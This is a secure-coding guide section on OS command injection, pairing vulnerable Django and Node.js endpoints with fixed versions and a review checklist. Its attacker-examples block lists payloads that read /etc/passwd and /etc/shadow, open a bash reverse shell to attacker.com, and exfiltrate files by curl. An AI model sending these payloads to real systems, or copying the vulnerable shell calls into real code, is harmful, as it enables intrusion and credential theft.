# 6. OS COMMAND INJECTION

**OWASP Category:** A03:2021 — Injection
**PortSwigger Lab:** OS command injection
**CWE:** CWE-78

---

## The Vulnerable Code

```python
# VULNERABLE — User input passed to shell command
# views.py

import os
from django.http import JsonResponse

def ping_server(request):
    host = request.GET.get('host', '')

    # Problem: User input directly in shell command
    output = os.popen(f"ping -c 3 {host}").read()

    return JsonResponse({'result': output})
```

```python
# VULNERABLE — subprocess with shell=True
import subprocess

def dns_lookup(request):
    domain = request.GET.get('domain', '')

    result = subprocess.run(
        f"nslookup {domain}",
        shell=True,  # Enables shell metacharacter interpretation
        capture_output=True,
        text=True
    )

    return JsonResponse({'output': result.stdout})
```

```javascript
// VULNERABLE — Node.js child_process
const { exec } = require('child_process');

app.get('/api/ping', (req, res) => {
    const host = req.query.host;

    // exec() uses shell — interprets metacharacters
    exec(`ping -c 3 ${host}`, (err, stdout) => {
        res.json({ result: stdout });
    });
});
```

**What an attacker does:**

```
# Command chaining
GET /api/ping?host=8.8.8.8;cat /etc/passwd
GET /api/ping?host=8.8.8.8 && whoami
GET /api/ping?host=8.8.8.8 | id
GET /api/ping?host=$(cat /etc/shadow)
GET /api/ping?host=8.8.8.8`whoami`

# Reverse shell
GET /api/ping?host=;bash -i >& /dev/tcp/attacker.com/4444 0>&1

# Data exfiltration
GET /api/ping?host=;curl attacker.com/$(cat /etc/passwd | base64)
```

---

## Fix — Tier 1: Avoid Shell, Use Libraries

```python
# FIXED — Use subprocess with shell=False (list arguments)

import subprocess
import re

def ping_server(request):
    host = request.GET.get('host', '')

    # Validate input — allowlist pattern
    if not re.match(r'^[a-zA-Z0-9.\-]+$', host):
        return JsonResponse(
            {'error': 'Invalid hostname'}, status=400
        )

    # shell=False + list args — metacharacters not interpreted
    result = subprocess.run(
        ['ping', '-c', '3', host],  # List — each arg is separate
        capture_output=True,
        text=True,
        timeout=10
    )

    return JsonResponse({'output': result.stdout})

# BEST PRACTICE — Use a Python library instead of shelling out

import socket

def dns_lookup(request):
    domain = request.GET.get('domain', '')

    if not re.match(r'^[a-zA-Z0-9.\-]+$', domain):
        return JsonResponse({'error': 'Invalid domain'}, status=400)

    # Python's socket module — no shell involved
    try:
        result = socket.getaddrinfo(domain, None)
        ips = list(set(r[4][0] for r in result))
        return JsonResponse({'ips': ips})
    except socket.gaierror:
        return JsonResponse({'error': 'DNS lookup failed'}, status=404)
```

```javascript
// FIXED — Node.js: Use execFile instead of exec

const { execFile } = require('child_process');

app.get('/api/ping', (req, res) => {
    const host = req.query.host;

    // Validate
    if (!/^[a-zA-Z0-9.\-]+$/.test(host)) {
        return res.status(400).json({ error: 'Invalid host' });
    }

    // execFile does NOT use shell — metacharacters are literal
    execFile('ping', ['-c', '3', host], (err, stdout) => {
        res.json({ result: stdout });
    });
});
```

**Source Code Review Checklist for Command Injection:**

```
☐ Search for os.system(), os.popen(), subprocess.run(shell=True)
☐ Search for exec(), execSync(), child_process in Node.js
☐ Search for Runtime.exec() in Java
☐ Check for backticks or $() in any string going to shell
☐ Verify shell=False on all subprocess calls
☐ Check for shlex.quote() usage (mitigation but not prevention)
☐ Look for alternatives: can a library replace the shell command?
☐ Verify strict input validation (allowlist, not denylist)
```
